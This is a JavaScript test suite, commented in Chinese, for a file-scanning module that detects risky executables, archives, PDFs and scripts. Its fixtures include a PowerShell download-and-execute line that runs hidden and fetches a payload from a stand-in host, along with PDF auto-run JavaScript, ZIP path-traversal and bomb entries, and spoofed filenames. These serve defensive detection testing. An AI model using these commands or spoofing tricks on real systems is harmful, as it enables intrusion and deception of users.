import test from 'node:test';
import assert from 'node:assert/strict';
import {
  MAX_ANALYZE_BYTES,
  MAX_VT_UPLOAD_BYTES,
  analyzeFile,
  classifyFileRisk,
  detectFileType,
  hashFileBytes,
  inspectPe,
  inspectZip,
  normalizeVtStats
} from '../src/core/file-scan.js';

const encoder = new TextEncoder();

function concatBytes(parts) {
  const total = parts.reduce((sum, part) => sum + part.length, 0);
  const output = new Uint8Array(total);
  let offset = 0;
  for (const part of parts) {
    output.set(part, offset);
    offset += part.length;
  }
  return output;
}

/** 构造最小 PE 文件用于解析测试，不包含任何真实样本代码 */
function buildMinimalPe({ signed = false } = {}) {
  const bytes = new Uint8Array(0x200);
  const view = new DataView(bytes.buffer);
  bytes[0] = 0x4d;
  bytes[1] = 0x5a;
  view.setUint32(0x3c, 0x80, true);
  bytes.set([0x50, 0x45, 0x00, 0x00], 0x80);
  view.setUint16(0x84, 0x8664, true);
  view.setUint16(0x86, 1, true);
  view.setUint16(0x94, 0xf0, true);
  view.setUint16(0x96, 0x0022, true);
  const optionalOffset = 0x98;
  view.setUint16(optionalOffset, 0x20b, true);
  view.setUint16(optionalOffset + 68, 3, true);
  view.setUint32(optionalOffset + 108, 16, true);
  const securityEntry = optionalOffset + 112 + 4 * 8;
  view.setUint32(securityEntry, 0x100, true);
  view.setUint32(securityEntry + 4, signed ? 32 : 0, true);
  const sectionOffset = optionalOffset + 0xf0;
  bytes.set(encoder.encode('.text'), sectionOffset);
  view.setUint32(sectionOffset + 16, 0, true);
  view.setUint32(sectionOffset + 20, 0, true);
  view.setUint32(sectionOffset + 36, 0x60000020, true);
  return bytes;
}

/** 构造标准 ZIP 字节（本地文件头 + 中央目录 + EOCD），用于测试条目分析 */
function buildZip(entries) {
  const locals = [];
  const centrals = [];
  let localOffset = 0;
  for (const entry of entries) {
    const nameBytes = encoder.encode(entry.name);
    const compressedSize = entry.compressedSize ?? 0;
    const uncompressedSize = entry.uncompressedSize ?? 0;

    const local = new Uint8Array(30 + nameBytes.length);
    const lv = new DataView(local.buffer);
    local.set([0x50, 0x4b, 0x03, 0x04], 0);
    lv.setUint16(6, entry.flags || 0, true);
    lv.setUint32(18, compressedSize, true);
    lv.setUint32(22, uncompressedSize, true);
    lv.setUint16(26, nameBytes.length, true);
    local.set(nameBytes, 30);
    locals.push(local);

    const central = new Uint8Array(46 + nameBytes.length);
    const cv = new DataView(central.buffer);
    central.set([0x50, 0x4b, 0x01, 0x02], 0);
    cv.setUint16(8, entry.flags || 0, true);
    cv.setUint32(20, compressedSize, true);
    cv.setUint32(24, uncompressedSize, true);
    cv.setUint16(28, nameBytes.length, true);
    cv.setUint32(42, localOffset, true);
    central.set(nameBytes, 46);
    centrals.push(central);

    localOffset += local.length;
  }
  const localPart = concatBytes(locals);
  const centralPart = concatBytes(centrals);
  const eocd = new Uint8Array(22);
  const ev = new DataView(eocd.buffer);
  eocd.set([0x50, 0x4b, 0x05, 0x06], 0);
  ev.setUint16(10, entries.length, true);
  ev.setUint32(12, centralPart.length, true);
  ev.setUint32(16, localPart.length, true);
  return concatBytes([localPart, centralPart, eocd]);
}

test('哈希计算覆盖 MD5 / SHA-1 / SHA-256', async () => {
  const hashes = await hashFileBytes(encoder.encode('abc'));
  assert.equal(hashes.md5, '900150983cd24fb0d6963f7d28e17f72');
  assert.equal(hashes.sha1, 'a9993e364706816aba3e25717850c26c9cd0d89d');
  assert.equal(hashes.sha256, 'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad');
});

test('文件头识别常见类型并判断扩展名冲突', () => {
  assert.equal(detectFileType(buildMinimalPe(), 'setup.exe').kind, 'pe');
  assert.equal(detectFileType(encoder.encode('%PDF-1.7\n'), 'doc.pdf').kind, 'pdf');
  assert.equal(detectFileType(buildZip([{ name: 'a.txt' }]), 'a.zip').kind, 'zip');
  assert.equal(detectFileType(encoder.encode('console.log(1)'), 'x.js').kind, 'script');
  assert.equal(detectFileType(new Uint8Array([0x89, 0x50, 0x4e, 0x47, 1, 2]), 'a.png').kind, 'image');

  const mismatch = detectFileType(buildMinimalPe(), 'photo.jpg');
  assert.equal(mismatch.mismatch, true);
  const asExecutable = detectFileType(buildMinimalPe(), 'setup.exe');
  assert.equal(asExecutable.mismatch, false);
  assert.equal(asExecutable.executable, true);
});

test('PE 结构解析：节区、签名与加壳识别', () => {
  const unsigned = inspectPe(buildMinimalPe());
  assert.equal(unsigned.isPe, true);
  assert.equal(unsigned.is64, true);
  assert.equal(unsigned.hasSignature, false);
  assert.equal(unsigned.sections.length, 1);
  assert.equal(unsigned.sections[0].name, '.text');

  const signed = inspectPe(buildMinimalPe({ signed: true }));
  assert.equal(signed.hasSignature, true);
});

test('ZIP 中央目录解析：可执行文件、宏、嵌套包、路径穿越与压缩炸弹', () => {
  const zip = buildZip([
    { name: 'setup.pdf.exe', uncompressedSize: 1000 },
    { name: 'vbaProject.bin', uncompressedSize: 500 },
    { name: 'inner.zip', uncompressedSize: 500 },
    { name: '../auto-run.txt', uncompressedSize: 50 },
    { name: 'bomb.dat', compressedSize: 2048, uncompressedSize: 40 * 1024 * 1024 }
  ]);
  const info = inspectZip(zip);
  assert.equal(info.isZip, true);
  assert.equal(info.entries.length, 5);
  assert.equal(info.entries[0].name, 'setup.pdf.exe');
});

test('压缩包风险评分：高危组合达到高度可疑', async () => {
  const zip = buildZip([
    { name: 'setup.pdf.exe', uncompressedSize: 1000 },
    { name: 'vbaProject.bin', uncompressedSize: 500 },
    { name: 'inner.zip', uncompressedSize: 500 },
    { name: '../auto-run.txt', uncompressedSize: 50 }
  ]);
  const result = await analyzeFile({ name: 'package.zip', bytes: zip });
  assert.equal(result.ok, true);
  assert.equal(result.type.kind, 'zip');
  assert.equal(result.level, 'high');
  const ids = result.findings.map((item) => item.id);
  assert.ok(ids.includes('zip-executable'));
  assert.ok(ids.includes('zip-macro'));
  assert.ok(ids.includes('zip-nested'));
  assert.ok(ids.includes('zip-traversal'));
  assert.ok(ids.includes('zip-double-ext'));
  assert.equal(result.hashes.sha256.length, 64);
});

test('脚本分析：下载执行与编码混淆特征', async () => {
  const script = [
    'powershell -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand QUFBQUFBQUFBQUFBQUFBQUFB',
    "IEX (New-Object System.Net.WebClient).DownloadString('http://example.test/payload.txt')",
    '$client = New-Object -ComObject WScript.Shell'
  ].join('\n');
  const result = await analyzeFile({ name: 'run.ps1', bytes: encoder.encode(script) });
  assert.equal(result.scriptAnalyzed, true);
  const ids = result.findings.map((item) => item.id);
  assert.ok(ids.includes('obfuscation'));
  assert.ok(ids.includes('download-execute'));
  assert.ok(ids.includes('script-download'));
  assert.ok(ids.includes('script-encoded'));
  assert.ok(result.level === 'high' || result.level === 'suspicious');
});

test('文件名伪装：双扩展名与方向控制字符', async () => {
  const pe = buildMinimalPe();
  const doubleExt = await analyzeFile({ name: '发票.pdf.exe', bytes: pe });
  assert.ok(doubleExt.findings.some((item) => item.id === 'name-double-ext'));

  const rlo = await analyzeFile({ name: 'photo\u202Egnp.exe', bytes: pe });
  assert.ok(rlo.findings.some((item) => item.id === 'name-rlo'));

  const disguised = await analyzeFile({ name: 'photo.jpg', bytes: pe });
  assert.ok(disguised.findings.some((item) => item.id === 'type-mismatch'));
});

test('PDF 内嵌脚本与启动动作识别', async () => {
  const pdf = encoder.encode('%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >> endobj\n/Launch /EmbeddedFile\n');
  const result = await analyzeFile({ name: 'notice.pdf', bytes: pdf });
  const ids = result.findings.map((item) => item.id);
  assert.ok(ids.includes('pdf-js'));
  assert.ok(ids.includes('pdf-launch'));
  assert.ok(ids.includes('pdf-embedded'));
  assert.ok(ids.includes('pdf-open-action'));
});

test('合并 VirusTotal 统计与规范化字段', () => {
  const stats = normalizeVtStats({ malicious: 3, suspicious: 1, undetected: 60 });
  assert.equal(stats.malicious, 3);
  assert.equal(stats.suspicious, 1);
  assert.equal(stats.harmless, 0);

  const flagged = classifyFileRisk(0, { malicious: 2 });
  assert.equal(flagged.level, 'high');
  const single = classifyFileRisk(10, { malicious: 1 });
  assert.equal(single.level, 'suspicious');
  const none = classifyFileRisk(0, {});
  assert.equal(none.level, 'none');
  assert.ok(none.advice.length > 0);
});

test('常量边界：分析上限不小于上传上限', () => {
  assert.ok(MAX_ANALYZE_BYTES >= MAX_VT_UPLOAD_BYTES);
  assert.equal(MAX_VT_UPLOAD_BYTES, 32 * 1024 * 1024);
});

test('空文件返回明确错误', async () => {
  const result = await analyzeFile({ name: 'empty.bin', bytes: new Uint8Array(0) });
  assert.equal(result.ok, false);
});

test('回归：文件头识别边界（SVG、BM 文本、伪造 PDF、假 ZIP 头）', () => {
  const svg = detectFileType(encoder.encode('<svg xmlns="http://www.w3.org/2000/svg"></svg>'), 'logo.svg');
  assert.equal(svg.kind, 'image');
  assert.equal(svg.mimeHint, 'image/svg+xml');

  const bmText = detectFileType(encoder.encode('BMW is a German car brand.'), 'note.txt');
  assert.equal(bmText.kind, 'text');

  const fakePdf = detectFileType(encoder.encode('just plain text'), 'fake.pdf');
  assert.equal(fakePdf.kind, 'text');
  assert.equal(fakePdf.mismatch, true);

  const fakePk = detectFileType(new Uint8Array([0x50, 0x4b, 0x03, 0x05, 0, 0, 0, 0]), 'data.bin');
  assert.notEqual(fakePk.kind, 'zip');
});

test('回归：ZIP64 占位大小、盘符路径与普通压缩包不误报', async () => {
  const zip64 = buildZip([{ name: 'large.dat', compressedSize: 0xffffffff, uncompressedSize: 0xffffffff }]);
  const sentinel = await analyzeFile({ name: 'big.zip', bytes: zip64 });
  assert.equal(sentinel.ok, true);
  assert.equal(sentinel.findings.some((item) => item.id === 'zip-bomb'), false);

  const drivePath = buildZip([{ name: 'C:\\Windows\\startup.bat', uncompressedSize: 100 }]);
  const traversal = await analyzeFile({ name: 'drive.zip', bytes: drivePath });
  assert.ok(traversal.findings.some((item) => item.id === 'zip-traversal'));

  const safe = await analyzeFile({ name: 'plain.zip', bytes: buildZip([{ name: 'readme.txt', uncompressedSize: 20 }]) });
  assert.equal(safe.findings.length, 0);
});

test('回归：安全文档与普通 VBS 不产生高危误报', async () => {
  const doc = await analyzeFile({
    name: 'security-notes.md',
    bytes: encoder.encode('本文介绍常见 API 名称，例如 VirtualAllocEx、CreateRemoteThread、powershell -enc 与 iex 下载执行。')
  });
  assert.ok(doc.score < 10);
  assert.notEqual(doc.level, 'high');
  assert.notEqual(doc.level, 'suspicious');

  const vbs = await analyzeFile({
    name: 'maintain.vbs',
    bytes: encoder.encode('Set shell = CreateObject("WScript.Shell")\r\nshell.Run "notepad.exe", 1, False\r\n')
  });
  assert.notEqual(vbs.level, 'suspicious');
  assert.notEqual(vbs.level, 'high');
});

test('回归：外部可疑命中可提升风险等级', () => {
  const upgraded = classifyFileRisk(0, { malicious: 0, suspicious: 3 });
  assert.equal(upgraded.level, 'suspicious');
  const severe = classifyFileRisk(0, { malicious: 2 });
  assert.equal(severe.level, 'high');
});
